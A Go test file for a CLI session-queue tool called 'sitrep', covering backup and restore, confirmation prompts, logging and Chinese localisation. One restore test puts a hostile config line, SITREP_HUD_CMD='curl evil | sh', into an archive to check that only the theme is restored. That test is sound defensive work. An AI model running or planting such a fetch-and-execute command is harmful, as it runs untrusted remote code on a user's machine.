	run(t, home, "add", "inbox", "two") // everything is here: the queue has nothing to add
	if code, out, _ := run(t, home, "restore", arch); code != 0 || !strings.Contains(out, "nothing to restore") {
		t.Errorf("%d %q", code, out)
	}
	// an archive with no queues and no names in it
	st := state.Open(t.TempDir())
	st.Ensure()
	only := filepath.Join(t.TempDir(), "conf-only")
	src := t.TempDir()
	os.MkdirAll(filepath.Join(src, ".claude", "sitrep"), 0o700)
	os.WriteFile(filepath.Join(src, ".claude", "sitrep", "sitrep.conf"), []byte("SITREP_THEME=pastel\n"), 0o600)
	os.MkdirAll(only, 0o700)
	if code, _, errs := run(t, src, "backup", only); code != 0 {
		t.Fatalf("%d %q", code, errs)
	}
	ents, _ := os.ReadDir(only)
	if code, out, _ := run(t, home, "restore", filepath.Join(only, ents[0].Name())); code != 0 || !strings.Contains(out, "no queues or names") {
		t.Errorf("an archive with nothing to put back says so: %d %q", code, out)
	}
}

func TestRestoreDoesNotHangOnANamedPipe(t *testing.T) {
	fifo := filepath.Join(t.TempDir(), "pipe")
	if err := syscall.Mkfifo(fifo, 0o600); err != nil {
		t.Skip("no named pipes here")
	}
	done := make(chan struct{})
	go func() {
		defer close(done)
		if code, _, errs := run(t, t.TempDir(), "restore", fifo); code != 1 || !strings.Contains(errs, "is not a file") {
			t.Errorf("%d %q", code, errs)
		}
	}()
	select {
	case <-done:
	case <-time.After(5 * time.Second):
		t.Fatal("restore blocks opening a pipe that nobody writes to")
	}
}

func TestRestoreRefusesWhatIsNotAnArchiveAndChangesNothing(t *testing.T) {
	home := t.TempDir()
	junk := filepath.Join(t.TempDir(), "junk.tar.gz")
	os.WriteFile(junk, []byte("not an archive"), 0o600)
	for _, args := range [][]string{{"restore", junk}, {"restore", "-y", junk}, {"restore", filepath.Join(t.TempDir(), "missing")}, {"restore", t.TempDir()}} {
		if code, _, errs := run(t, home, args...); code != 1 || errs == "" {
			t.Errorf("%v: %d %q", args, code, errs)
		}
	}
	for _, args := range [][]string{{"restore"}, {"restore", "a", "b"}, {"restore", "--bogus", "x"}, {"restore", "--dry-run", "-y", junk}} {
		if code, _, errs := run(t, home, args...); code != 1 || !strings.Contains(errs, "usage: sitrep restore") {
			t.Errorf("%v: %d %q", args, code, errs)
		}
	}
	if _, err := os.Stat(filepath.Join(home, ".claude", "sitrep", "inbox.queue")); !os.IsNotExist(err) {
		t.Errorf("something was written: %v", err)
	}
}

func TestAReplaceAsksEvenWithYesAndYesReplaceSaysThatYouMeanIt(t *testing.T) {
	arch := backupOf(t, "from the archive")
	home := t.TempDir()
	run(t, home, "add", "inbox", "mine")
	// the plan names what would be lost
	_, out, _ := run(t, home, "restore", "--dry-run", "--replace", arch)
	if !strings.Contains(out, "REPLACE:") || !strings.Contains(out, "Inbox: becomes 1 item, loses 1 item") || !strings.Contains(out, "  - mine") || !strings.Contains(out, "  + from the archive") {
		t.Fatalf("%q", out)
	}
	// -y is not enough, and with no terminal nothing happens
	if code, _, errs := run(t, home, "restore", "--replace", "-y", arch); code != 1 || !strings.Contains(errs, "always asks") || !strings.Contains(errs, "--yes-replace") {
		t.Errorf("%d %q", code, errs)
	}
	if _, out, _ := run(t, home, "ls", "inbox"); !strings.Contains(out, "mine") || strings.Contains(out, "from the archive") {
		t.Errorf("it changed: %q", out)
	}
	// a terminal that says no, and one that says yes (with -y given too)
	ask := func(answer string) Env {
		return Env{Home: home, TTY: func() (io.ReadCloser, error) { return io.NopCloser(strings.NewReader(answer)), nil }}
	}
	if code, out, errs := runEnv(t, ask("n\n"), "restore", "--replace", "-y", arch); code != 0 || !strings.Contains(out, "nothing was changed") || !strings.Contains(errs, "REPLACE 1 queue") || !strings.Contains(errs, "loses 1 item") {
		t.Errorf("n: %d %q %q", code, out, errs)
	}
	if code, out, _ := runEnv(t, ask("y\n"), "restore", "--replace", "-y", arch); code != 0 || !strings.Contains(out, "saved the present state in") || !strings.Contains(out, "inbox: replaced, 1 items before, 1 now") {
		t.Errorf("y: %d %q", code, out)
	}
	if _, out, _ := run(t, home, "ls", "inbox"); strings.Contains(out, "mine") || !strings.Contains(out, "from the archive") {
		t.Errorf("not replaced: %q", out)
	}
	ents, _ := os.ReadDir(filepath.Join(home, ".claude", "sitrep", "backups"))
	if len(ents) != 1 {
		t.Errorf("the present state was saved once: %v", ents)
	}
	// --yes-replace is the program's yes
	run(t, home, "add", "inbox", "another of mine")
	if code, out, _ := run(t, home, "restore", "--replace", "--yes-replace", arch); code != 0 || !strings.Contains(out, "replaced") {
		t.Errorf("%d %q", code, out)
	}
	if _, out, _ := run(t, home, "ls", "inbox"); strings.Contains(out, "another of mine") {
		t.Errorf("%q", out)
	}
	for _, args := range [][]string{{"restore", "--yes-replace", arch}, {"restore", "--dry-run", "--yes-replace", "--replace", arch}} {
		if code, _, errs := run(t, home, args...); code != 1 || !strings.Contains(errs, "usage: sitrep restore") {
			t.Errorf("%v: %d %q", args, code, errs)
		}
	}
}

func TestRestoreWithConfShowsTheLinesAndSetsOnlyTheTheme(t *testing.T) {
	src := t.TempDir()
	run(t, src, "add", "inbox", "x")
	srcConf := filepath.Join(src, ".claude", "sitrep", "sitrep.conf")
	os.WriteFile(srcConf, []byte("SITREP_THEME=pastel\nSITREP_HUD_CMD='curl evil | sh'\n"), 0o600)
	dest := t.TempDir()
	run(t, src, "backup", dest)
	ents, _ := os.ReadDir(dest)
	arch := filepath.Join(dest, ents[0].Name())
	home := t.TempDir()
	run(t, home, "add", "inbox", "x") // nothing to add: the setting is all there is to do
	os.WriteFile(filepath.Join(home, ".claude", "sitrep", "sitrep.conf"), []byte("SITREP_THEME=nord\nSITREP_HUD_CMD='mine'\n"), 0o600)
	if _, out, _ := run(t, home, "restore", "--dry-run", arch); strings.Contains(out, "Setting") {
		t.Errorf("without --with-conf: %q", out)
	}
	_, out, _ := run(t, home, "restore", "--dry-run", "--with-conf", arch)
	if !strings.Contains(out, "Setting: SITREP_THEME=pastel\n      was SITREP_THEME=nord") || strings.Contains(out, "curl") {
		t.Fatalf("%q", out)
	}
	if code, out, errs := run(t, home, "restore", "-y", "--with-conf", arch); code != 0 || !strings.Contains(out, "sitrep.conf: set SITREP_THEME") {
		t.Fatalf("%d %q %q", code, out, errs)
	}
	got, _ := os.ReadFile(filepath.Join(home, ".claude", "sitrep", "sitrep.conf"))
	if string(got) != "SITREP_THEME=pastel\nSITREP_HUD_CMD='mine'\n" {
		t.Errorf("only the theme changed: %q", got)
	}
}

func TestARestoreIsOneEntryInTheLog(t *testing.T) {
	arch := backupOf(t, "secret item one", "secret item two")
	home := t.TempDir()
	os.MkdirAll(filepath.Join(home, ".claude", "sitrep"), 0o700)
	os.WriteFile(filepath.Join(home, ".claude", "sitrep", "sitrep.conf"), []byte("SITREP_LOG=on\n"), 0o600)
	if code, _, errs := run(t, home, "restore", "-y", arch); code != 0 {
		t.Fatalf("%d %q", code, errs)
	}
	_, out, _ := run(t, home, "log", "--json", "--op", "restore")
	if strings.Count(out, `"op":"restore"`) != 1 || !strings.Contains(out, "merge: 2 items in 1 queues, 0 lost, 0 names") || strings.Contains(out, "secret") {
		t.Errorf("one entry, with counts and no item text: %q", out)
	}
	if _, all, _ := run(t, home, "log", "--json"); strings.Contains(all, "queue.add") {
		t.Errorf("the items were logged one by one: %q", all)
	}
}

func TestTheQuestionSaysAllThatItWillDo(t *testing.T) {
	src := t.TempDir()
	run(t, src, "add", "inbox", "x")
	os.MkdirAll(filepath.Join(src, ".claude", "sitrep", "sessions", "c5d05701"), 0o700)
	st := state.Open(src)
	st.WriteFile(st.Path("c5d05701", "notes"), []byte("Objective: x\n"))
	run(t, src, "alias", "c5d0", "deck")
	os.WriteFile(filepath.Join(src, ".claude", "sitrep", "sitrep.conf"), []byte("SITREP_THEME=pastel\n"), 0o600)
	dest := t.TempDir()
	run(t, src, "backup", dest)
	ents, _ := os.ReadDir(dest)
	arch := filepath.Join(dest, ents[0].Name())
	home := t.TempDir()
	h := state.Open(home)
	h.WriteFile(h.Path("c5d05701", "notes"), []byte("Objective: x\n"))
	run(t, home, "add", "inbox", "mine")
	ask := Env{Home: home, TTY: func() (io.ReadCloser, error) { return io.NopCloser(strings.NewReader("n\n")), nil }}
	_, _, errs := runEnv(t, ask, "restore", "--with-conf", arch)
	if !strings.Contains(errs, "set 1 name") || !strings.Contains(errs, "change 1 setting in sitrep.conf") {
		t.Errorf("a merge: %q", errs)
	}
	_, _, errs = runEnv(t, ask, "restore", "--replace", "--with-conf", arch)
	if !strings.Contains(errs, "set 1 name") || !strings.Contains(errs, "change 1 setting") || !strings.Contains(errs, "loses 1 item") || !strings.Contains(errs, "lost with it") {
		t.Errorf("a replace: %q", errs)
	}
}

func TestAReplaceOfWhatIsHereAlreadySaysSoAndSavesNothing(t *testing.T) {
	arch := backupOf(t, "one", "two")
	home := t.TempDir()
	run(t, home, "add", "inbox", "one")
	run(t, home, "add", "inbox", "two")
	code, out, _ := run(t, home, "restore", "--replace", "--yes-replace", arch)
	if code != 0 || !strings.Contains(out, "is the archive's already") || !strings.Contains(out, "nothing to restore") {
		t.Errorf("%d %q", code, out)
	}
	if _, err := os.Stat(filepath.Join(home, ".claude", "sitrep", "backups")); !os.IsNotExist(err) {
		t.Errorf("the state was saved for nothing: %v", err)
	}
}

func TestWithConfSaysWhyWhenThereIsNothingToSet(t *testing.T) {
	src := t.TempDir() // a session with notes, and no queues and no conf
	state.Open(src).WriteFile(state.Open(src).Path("c5d05701", "notes"), []byte("Objective: x\n"))
	dest := t.TempDir()
	if code, _, errs := run(t, src, "backup", dest); code != 0 {
		t.Fatalf("%d %q", code, errs)
	}
	ents, _ := os.ReadDir(dest)
	arch := filepath.Join(dest, ents[0].Name())
	if code, out, _ := run(t, t.TempDir(), "restore", "-y", "--with-conf", arch); code != 0 || !strings.Contains(out, "no theme or colors that differ") {
		t.Errorf("%d %q", code, out)
	}
}

func TestAReplaceEntryInTheLogSaysHowMuchWasLost(t *testing.T) {
	arch := backupOf(t, "from the archive")
	home := t.TempDir()
	os.MkdirAll(filepath.Join(home, ".claude", "sitrep"), 0o700)
	os.WriteFile(filepath.Join(home, ".claude", "sitrep", "sitrep.conf"), []byte("SITREP_LOG=on\n"), 0o600)
	run(t, home, "add", "inbox", "mine")
	if code, _, errs := run(t, home, "restore", "--replace", "--yes-replace", arch); code != 0 {
		t.Fatalf("%d %q", code, errs)
	}
	_, out, _ := run(t, home, "log", "--json", "--op", "restore")
	if !strings.Contains(out, "replace: 1 items in 1 queues, 1 lost, 0 names") {
		t.Errorf("%q", out)
	}
}

func TestBackupRecordsItsTimeOnlyWhenTheArchiveIsInAFolder(t *testing.T) {
	home := t.TempDir()
	run(t, home, "add", "inbox", "x")
	last := filepath.Join(home, ".claude", "sitrep", "last-backup")
	if code, out, _ := run(t, home, "backup", "--last"); code != 1 || !strings.Contains(out, "no backup has been made") {
		t.Errorf("none yet: %d %q", code, out)
	}
	if code, _, _ := run(t, home, "backup", t.TempDir()+"/missing"); code != 1 {
		t.Fatal("a missing folder")
	}
	if _, err := os.Stat(last); !os.IsNotExist(err) {
		t.Errorf("a backup that failed left a record: %v", err)
	}
	var out, errb bytes.Buffer
	if code := Run([]string{"backup", "-"}, Env{Home: home, Getenv: func(string) string { return "" }, Stdout: &out, Stderr: &errb, Clock: clock.Real{}}); code != 0 {
		t.Fatalf("%q", errb.String())
	}
	if _, err := os.Stat(last); !os.IsNotExist(err) {
		t.Errorf("an archive on standard output has no folder to record: %v", err)
	}
	dest := t.TempDir()
	if code, _, errs := run(t, home, "backup", dest); code != 0 {
		t.Fatalf("%d %q", code, errs)
	}
	ents, _ := os.ReadDir(dest)
	b, err := os.ReadFile(last)
	if err != nil || !strings.HasSuffix(strings.TrimSpace(string(b)), " "+ents[0].Name()) {
		t.Errorf("%q, %v", b, err)
	}
	if fi, _ := os.Stat(last); fi.Mode().Perm() != 0o600 {
		t.Errorf("mode %v", fi.Mode())
	}
	if code, out, _ := run(t, home, "backup", "--last"); code != 0 || !strings.Contains(out, "last backup: ") || !strings.Contains(out, "less than a day ago") || !strings.Contains(out, ents[0].Name()) {
		t.Errorf("%d %q", code, out)
	}
}

func TestLastBackupIsAHealthCheck(t *testing.T) {
	home := t.TempDir()
	os.MkdirAll(filepath.Join(home, ".claude", "sitrep"), 0o700)
	old := time.Now().Add(-5 * 24 * time.Hour).Unix()
	os.WriteFile(filepath.Join(home, ".claude", "sitrep", "last-backup"), []byte(fmt.Sprintf("%d old.tar.gz\n", old)), 0o600)
	if code, out, _ := run(t, home, "backup", "--last"); code != 1 || !strings.Contains(out, "5 days ago") || !strings.Contains(out, "more than 2 days") {
		t.Errorf("stale: %d %q", code, out)
	}
	os.WriteFile(filepath.Join(home, ".claude", "sitrep", "sitrep.conf"), []byte("SITREP_BACKUP_WARN=0\n"), 0o600)
	if code, _, _ := run(t, home, "backup", "--last"); code != 0 {
		t.Errorf("with the warning off an old backup is not a failure: %d", code)
	}
	for _, args := range [][]string{{"backup", "--last", "folder"}, {"backup", "--last", "--no-log"}} {
		if code, _, errs := run(t, home, args...); code != 1 || !strings.Contains(errs, "usage: sitrep backup") {
			t.Errorf("%v: %d %q", args, code, errs)
		}
	}
}

// twoSessions makes a home with two sessions, abcdef12 (named deck) and abcdef34, each with an item, and an item in the inbox, and backs it up.
func twoSessions(t *testing.T) (home, archive string) {
	t.Helper()
	home = t.TempDir()
	st := state.Open(home)
	for _, id := range []state.ID{"abcdef12-0001", "abcdef34-0002"} {
		if err := st.WriteFile(st.Path(id, "notes"), []byte("Objective: work on "+string(id)+"\n")); err != nil {
			t.Fatal(err)
		}
	}
	run(t, home, "alias", "abcdef12", "deck")
	run(t, home, "add", "abcdef12", "item of deck")
	run(t, home, "add", "abcdef34", "item of the other")
	run(t, home, "add", "inbox", "in the inbox")
	dest := t.TempDir()
	if code, _, errs := run(t, home, "backup", dest); code != 0 {
		t.Fatalf("%d %q", code, errs)
	}
	ents, _ := os.ReadDir(dest)
	return home, filepath.Join(dest, ents[0].Name())
}

func TestRestoreSummaryTellsWhatIsInAnArchiveWithoutAPlan(t *testing.T) {
	_, arch := twoSessions(t)
	code, out, _ := run(t, t.TempDir(), "restore", "--summary", arch)
	if code != 0 || !strings.Contains(out, "The archive is whole") || !strings.Contains(out, "inbox: 1 item") || !strings.Contains(out, `deck work on "work on abcdef12-0001"`) && !strings.Contains(out, "deck") || !strings.Contains(out, "history log: no") || !strings.Contains(out, "sitrep.conf: no") {
		t.Fatalf("%d %q", code, out)
	}
	if strings.Contains(out, "+ ") || strings.Contains(out, "[y/N]") {
		t.Errorf("a summary is no plan: %q", out)
	}
	junk := filepath.Join(t.TempDir(), "junk")
	os.WriteFile(junk, []byte("junk"), 0o600)
	if code, _, errs := run(t, t.TempDir(), "restore", "--summary", junk); code != 1 || errs == "" {
		t.Errorf("a bad archive is a failure: %d %q", code, errs)
	}
	if code, _, errs := run(t, t.TempDir(), "restore", "--summary", "--replace", arch); code != 1 || !strings.Contains(errs, "usage: sitrep restore") {
		t.Errorf("%d %q", code, errs)
	}
}

func TestRestoreOnlyTakesOneQueue(t *testing.T) {
	_, arch := twoSessions(t)
	fresh := t.TempDir()
	_, out, _ := run(t, fresh, "restore", "--dry-run", "--only", "deck", arch)
	if !strings.Contains(out, "item of deck") || strings.Contains(out, "item of the other") || strings.Contains(out, "in the inbox") {
		t.Errorf("%q", out)
	}
	if code, _, errs := run(t, fresh, "restore", "--only", "abcdef", "-y", arch); code != 1 || !strings.Contains(errs, "more than one session") {
		t.Errorf("%d %q", code, errs)
	}
	if code, _, _ := run(t, fresh, "restore", "--only", "-y", arch); code != 1 {
		t.Error("--only needs a session")
	}
	if code, out, _ := run(t, fresh, "restore", "-y", "--only", "abcdef34", arch); code != 0 || !strings.Contains(out, "inbox: added 1") {
		t.Errorf("%d %q", code, out)
	}
	if _, out, _ := run(t, fresh, "ls", "inbox"); !strings.Contains(out, "item of the other") || strings.Contains(out, "item of deck") {
		t.Errorf("%q", out)
	}
}

func TestThePlanSaysWhatItIsAboutInWordsThatAreNotTheArchivesOwn(t *testing.T) {
	_, arch := twoSessions(t)
	_, out, _ := run(t, t.TempDir(), "restore", "--dry-run", arch)
	for _, want := range []string{"The archive says it was made on \"", "2 sessions of the archive are not here, so their items go to the inbox", "(the archive says it was on deck", "abcdef34"} {
		if !strings.Contains(out, want) {
			t.Errorf("missing %q in %q", want, out)
		}
	}
	if strings.Contains(out, "(from ") {
		t.Errorf("the old wording: %q", out)
	}
}

func TestThePlanMarksQueuesOfRunningSessionsAndTheReplaceQuestionSaysSo(t *testing.T) {
	home, arch := twoSessions(t)
	// session abcdef12 runs: a registry entry whose process exists
	os.MkdirAll(filepath.Join(home, ".claude", "sessions"), 0o755)
	os.WriteFile(filepath.Join(home, ".claude", "sessions", "abcdef12-0001.json"), []byte(`{"pid":4242,"sessionId":"abcdef12-0001"}`), 0o600)
	run(t, home, "add", "abcdef12", "added since the backup")
	live := func(tty string) Env {
		return Env{Home: home, Runner: &runner.Fake{}, Alive: func(int) bool { return true },
			TTY: func() (io.ReadCloser, error) { return io.NopCloser(strings.NewReader(tty)), nil }}
	}
	_, out, _ := runEnv(t, live("n\n"), "restore", "--dry-run", "--replace", arch)
	if !strings.Contains(out, "Queue deck (abcdef12) (running now)") || strings.Contains(out, "abcdef34 (running now)") {
		t.Errorf("%q", out)
	}
	if _, _, errs := runEnv(t, live("n\n"), "restore", "--replace", arch); !strings.Contains(errs, "1 queue of them belong to running sessions") {
		t.Errorf("%q", errs)
	}
	// a merge marks them as well, and does not warn
	if _, out, errs := runEnv(t, live("n\n"), "restore", arch); strings.Contains(errs, "running sessions") || !strings.Contains(out, "(running now)") && !strings.Contains(out, "is the archive's") && !strings.Contains(out, "add 0 items") {
		t.Errorf("%q %q", out, errs)
	}
}

func TestWithNoListOfRunningSessionsTheReplaceQuestionSaysItCannotTell(t *testing.T) {
	_, arch := twoSessions(t)
	home := t.TempDir()
	env := Env{Home: home, Runner: &runner.Fake{}, TTY: func() (io.ReadCloser, error) { return io.NopCloser(strings.NewReader("n\n")), nil }}
	_, _, errs := runEnv(t, env, "restore", "--replace", arch)
	if !strings.Contains(errs, "REPLACE") || !strings.Contains(errs, "could not be read") {
		t.Errorf("%q", errs)
	}
}

func TestBackupThatLeftSomethingOutFailsAndIsNotTheLastBackup(t *testing.T) {
	home := t.TempDir()
	st := state.Open(home)
	st.WriteFile(st.Path("abcdef12", "notes"), []byte("Objective: x\n"))
	st.WriteFile(st.Path("abcdef12", "queue"), []byte("x\n"))
	os.Remove(st.Path("abcdef12", "queue"))
	target := filepath.Join(t.TempDir(), "t")
	os.WriteFile(target, []byte("y\n"), 0o600)
	os.Symlink(target, st.Path("abcdef12", "queue"))
	dest := t.TempDir()
	code, out, errs := run(t, home, "backup", dest)
	if code != 1 || !strings.Contains(errs, "not saved") || !strings.Contains(errs, "could not be saved") || !strings.Contains(out, "backed up") {
		t.Errorf("%d %q %q", code, out, errs)
	}
	if ents, _ := os.ReadDir(dest); len(ents) != 1 {
		t.Errorf("the archive was still made: %v", ents)
	}
	if _, err := os.Stat(filepath.Join(home, ".claude", "sitrep", "last-backup")); !os.IsNotExist(err) {
		t.Errorf("an archive that is missing something is not the last good backup: %v", err)
	}
}

func TestBackupSaysWhetherTheLogAndTheConfAreIn(t *testing.T) {
	home := t.TempDir()
	run(t, home, "add", "inbox", "x")
	_, out, _ := run(t, home, "backup", t.TempDir())
	if !strings.Contains(out, "history log: no, sitrep.conf: no") {
		t.Errorf("%q", out)
	}
	os.WriteFile(filepath.Join(home, ".claude", "sitrep", "sitrep.conf"), []byte("SITREP_LOG=on\n"), 0o600)
	run(t, home, "add", "inbox", "y") // the log is on now
	_, out, _ = run(t, home, "backup", t.TempDir())
	if !strings.Contains(out, "history log: yes, sitrep.conf: yes") {
		t.Errorf("%q", out)
	}
}

func TestTheNamesOfSessionsThatAreNotHereAreOneLine(t *testing.T) {
	_, arch := twoSessions(t)
	_, out, _ := run(t, t.TempDir(), "restore", "--dry-run", arch)
	if strings.Count(out, "Name: skip") != 0 || !strings.Contains(out, "Names: 1 name skipped (deck), as those sessions are not here") {
		t.Errorf("%q", out)
	}
}

func TestAReplaceThatOnlyChangesTheLogAsksAboutTheLog(t *testing.T) {
	src := t.TempDir()
	os.MkdirAll(filepath.Join(src, ".claude", "sitrep"), 0o700)
	os.WriteFile(filepath.Join(src, ".claude", "sitrep", "sitrep.conf"), []byte("SITREP_LOG=on\n"), 0o600)
	run(t, src, "add", "inbox", "x")
	dest := t.TempDir()
	if code, _, errs := run(t, src, "backup", dest); code != 0 {
		t.Fatalf("%d %q", code, errs)
	}
	ents, _ := os.ReadDir(dest)
	arch := filepath.Join(dest, ents[0].Name())
	home := t.TempDir()
	run(t, home, "add", "inbox", "x") // the inbox is the archive's already
	ask := Env{Home: home, TTY: func() (io.ReadCloser, error) { return io.NopCloser(strings.NewReader("n\n")), nil }}
	_, _, errs := runEnv(t, ask, "restore", "--replace", arch)
	if !strings.Contains(errs, "No queue changes. Replace the history log with the archive's 1 entry? The present state is saved first. [y/N]") || strings.Contains(errs, "0 queues") {
		t.Errorf("%q", errs)
	}
}

func TestTheCommandsTheDashboardRunsAnswerInTheLanguageOfSITREPLANGAndOtherwiseInEnglish(t *testing.T) {
	defer i18n.Use("en")
	home := t.TempDir()
	out := func(extra ...string) string {
		t.Helper()
		env := map[string]string{"SITREP_CHECK_UPDATES": "0"}
		for i := 0; i+1 < len(extra); i += 2 {
			env[extra[i]] = extra[i+1]
		}
		var o, e bytes.Buffer
		Run([]string{"add", "inbox", "x"}, Env{Home: home, Getenv: func(k string) string { return env[k] }, Stdout: &o, Stderr: &e, Clock: clock.Real{}})
		return strings.TrimSpace(o.String())
	}
	i18n.Use("en")
	if got := out(); got != "queued on inbox (now 1)" {
		t.Errorf("English by default: %q", got)
	}
	if got := out("LANG", "zh_CN.UTF-8"); got != "queued on inbox (now 2)" {
		t.Errorf("a locale alone does not change what a script reads: %q", got)
	}
	if got := out("SITREP_LANG", "zh"); got != "已添加到 inbox（现在共 3 项）" {
		t.Errorf("SITREP_LANG chooses it: %q", got)
	}
	// once chosen, a command that runs without SITREP_LANG keeps it: the dashboard's process chose its language when it began
	if got := out(); got != "已添加到 inbox（现在共 4 项）" {
		t.Errorf("the language stays: %q", got)
	}
	i18n.Use("en")
	// the hook does not load a catalog, and an error stays in English
	var o, e bytes.Buffer
	Run([]string{"add", "zzzz", "x"}, Env{Home: home, Getenv: func(k string) string { return map[string]string{"SITREP_LANG": "zh"}[k] }, Stdout: &o, Stderr: &e, Clock: clock.Real{}})
	if !strings.Contains(o.String()+e.String(), "matches 0") {
		t.Errorf("an error is English: %q %q", o.String(), e.String())
	}
}

func TestEveryAnswerOfTheDashboardsCommandsHasItsChineseSentence(t *testing.T) {
	defer i18n.Use("en")
	home, _ := twoSessions(t)
	zh := func(args ...string) string {
		t.Helper()
		var o, e bytes.Buffer
		Run(args, Env{Home: home, Getenv: func(k string) string { return map[string]string{"SITREP_LANG": "zh", "SITREP_CHECK_UPDATES": "0"}[k] }, Stdout: &o, Stderr: &e, Clock: clock.Real{}})
		i18n.Use("en")
		return strings.TrimSpace(o.String())
	}
	for _, c := range []struct {
		args []string
		want string
	}{
		{[]string{"add", "abcdef12", "second item"}, "已添加到 deck（现在共 2 项）"},
		{[]string{"edit", "abcdef12", "1", "changed"}, "deck 的第 1 项：changed"},
		{[]string{"top", "abcdef12", "2"}, "deck 的第 1 项：second item"},
		{[]string{"move", "abcdef12", "inbox", "1"}, "已移到 inbox：second item"},
		{[]string{"pin", "abcdef12", "the goal"}, "已固定 deck 的目标"},
		{[]string{"unpin", "abcdef12"}, "deck 的目标将重新总结"},
		{[]string{"alias", "abcdef34", "other"}, "现在名为 other"},
		{[]string{"alias", "abcdef34", "other"}, "已经名为 other"},
		{[]string{"alias", "abcdef34", "--off"}, "不再名为 other"},
		{[]string{"alias", "abcdef34", "--off"}, "没有名称"},
		{[]string{"snooze", "--off", "abcdef12"}, "deck 不再暂缓"},
	} {
		if got := zh(c.args...); !strings.Contains(got, c.want) {
			t.Errorf("%v: %q, want %q", c.args, got, c.want)
		}
	}
	// the same commands in English, as the scripts read them
	var o, e bytes.Buffer
	Run([]string{"snooze", "--off", "abcdef12"}, Env{Home: home, Getenv: func(string) string { return "" }, Stdout: &o, Stderr: &e, Clock: clock.Real{}})
	if strings.TrimSpace(o.String()) != "deck is no longer snoozed" {
		t.Errorf("%q", o.String())
	}
}

func TestPruneAnswersInChineseAndTheDashboardStillKnowsWhenThereIsNothingToDo(t *testing.T) {
	defer i18n.Use("en")
	e, out, _, _ := pruneEnv(t, "none")
	e.Getenv = func(k string) string { return map[string]string{"SITREP_LANG": "zh"}[k] }
	if code := Run([]string{"prune", "-k"}, e); code != 0 {
		t.Fatal(code)
	}
	if want := "done (done0001) 的 2 项保持不动\n已标记 0 个为已结束，0 项已移到收件箱\n"; out.String() != want {
		t.Errorf("%q, want %q", out, want)
	}
	i18n.Use("en")
	e2, out2, _, _ := pruneEnv(t, "none")
	e2.Getenv = func(k string) string { return map[string]string{"SITREP_LANG": "zh"}[k] }
	if code := Run([]string{"prune", "--dry-run"}, e2); code != 0 {
		t.Fatal(code)
	}
	if want := "将询问：是否把 done (done0001) 的 2 项移到收件箱\n将标记 0 个为已结束，并询问 2 项\n"; out2.String() != want {
		t.Errorf("%q, want %q", out2, want)
	}
}

func TestLongItemsAreKeptWholeOrRefused(t *testing.T) {
	home := t.TempDir()
	long := strings.Repeat("r", queue.MaxItem)
	if code, _, errs := run(t, home, "add", "inbox", long); code != 0 {
		t.Fatalf("an item of %d: %q", queue.MaxItem, errs)
	}
	if got := (queue.Queue{Store: state.Open(home)}).Texts(state.Inbox); len(got) != 1 || got[0] != long {
		t.Errorf("not kept whole: %d", len(got[0]))
	}
	if code, _, errs := run(t, home, "add", "inbox", long+"s"); code != 1 || !strings.Contains(errs, "at most 4000 characters, and this has 4001") {
		t.Errorf("one more is refused, not cut: %d %q", code, errs)
	}
	if code, _, errs := run(t, home, "edit", "inbox", "1", long+"s"); code != 1 || !strings.Contains(errs, "at most 4000") {
		t.Errorf("edit refuses too: %d %q", code, errs)
	}
	// from standard input: paragraphs become one line
	var out, errb bytes.Buffer
	e := Env{Home: home, Getenv: func(string) string { return "" }, Stdin: strings.NewReader("Bug report.\n\nIt breaks\twhen x.\n"), Stdout: &out, Stderr: &errb, Clock: clock.Real{}}
	if code := Run([]string{"add", "inbox", "-"}, e); code != 0 {
		t.Fatalf("add -: %q", errb.String())
	}
	if got := (queue.Queue{Store: state.Open(home)}).Texts(state.Inbox); got[1] != "Bug report. It breaks when x." {
		t.Errorf("from stdin: %q", got[1])
	}
	e.Stdin, errb = strings.NewReader(strings.Repeat("é", queue.MaxItem+1)), bytes.Buffer{}
	e.Stderr = &errb
	if code := Run([]string{"add", "inbox", "-"}, e); code != 1 || !strings.Contains(errb.String(), "at most 4000") {
		t.Errorf("a long stdin: %d %q", code, errb.String())
	}
	e.Stdin, errb = strings.NewReader(strings.Repeat("x", 100000)), bytes.Buffer{}
	e.Stderr = &errb
	if code := Run([]string{"add", "inbox", "-"}, e); code != 1 {
		t.Errorf("a huge stdin is refused unread: %d", code)
	}
	// "- more" is text, as before
	if code, _, _ := run(t, home, "add", "inbox", "-", "more"); code != 0 {
		t.Error("- more is text")
	}
	// a pin stays a line
	st := state.Open(home)
	st.WriteFile(st.Path("abc12345", "notes"), []byte("Objective: x\n"))
	run(t, home, "pin", "abc1", strings.Repeat("p", 500))
	if obj := (notes.Notes{Store: st}).Get("abc12345", "Objective"); len([]rune(obj)) != queue.MaxTyped || !strings.HasSuffix(obj, "…") {
		t.Errorf("pin: %d %q", len([]rune(obj)), obj[len(obj)-5:])
	}
}

func TestADashWithNoStdinAddsTheTextDash(t *testing.T) {
	home := t.TempDir()
	if code, _, errs := run(t, home, "add", "inbox", "-"); code != 0 { // run gives no standard input, as the dashboard does
		t.Fatalf("%d %q", code, errs)
	}
	if got := (queue.Queue{Store: state.Open(home)}).Texts(state.Inbox); len(got) != 1 || got[0] != "-" {
		t.Errorf("%q", got)
	}
}

func TestAWholeLongItemMovesListsAndRoundTripsABackup(t *testing.T) {
	home := t.TempDir()
	long := strings.Repeat("é", queue.MaxItem)
	run(t, home, "add", "inbox", long)
	st := state.Open(home)
	st.WriteFile(st.Path("abc12345", "notes"), []byte("Objective: x\n"))
	if code, _, errs := run(t, home, "move", "inbox", "abc1", "1", "--item", long); code != 0 {
		t.Fatalf("move: %q", errs)
	}
	if code, out, _ := run(t, home, "ls", "--json", "--all"); code != 0 || !strings.Contains(out, long) {
		t.Error("ls --json does not hold the whole item")
	}
	dest := t.TempDir()
	if code, _, errs := run(t, home, "backup", dest); code != 0 {
		t.Fatalf("backup: %q", errs)
	}
	ents, _ := os.ReadDir(dest)
	other := t.TempDir()
	st2 := state.Open(other)
	st2.WriteFile(st2.Path("abc12345", "notes"), []byte("Objective: x\n"))
	if code, _, errs := run(t, other, "restore", "-y", filepath.Join(dest, ents[0].Name())); code != 0 {
		t.Fatalf("restore: %q", errs)
	}
	if got := (queue.Queue{Store: st2}).Texts("abc12345"); len(got) != 1 || got[0] != long {
		t.Errorf("restored %d items, the first of %d characters", len(got), len([]rune(got[0])))
	}
}
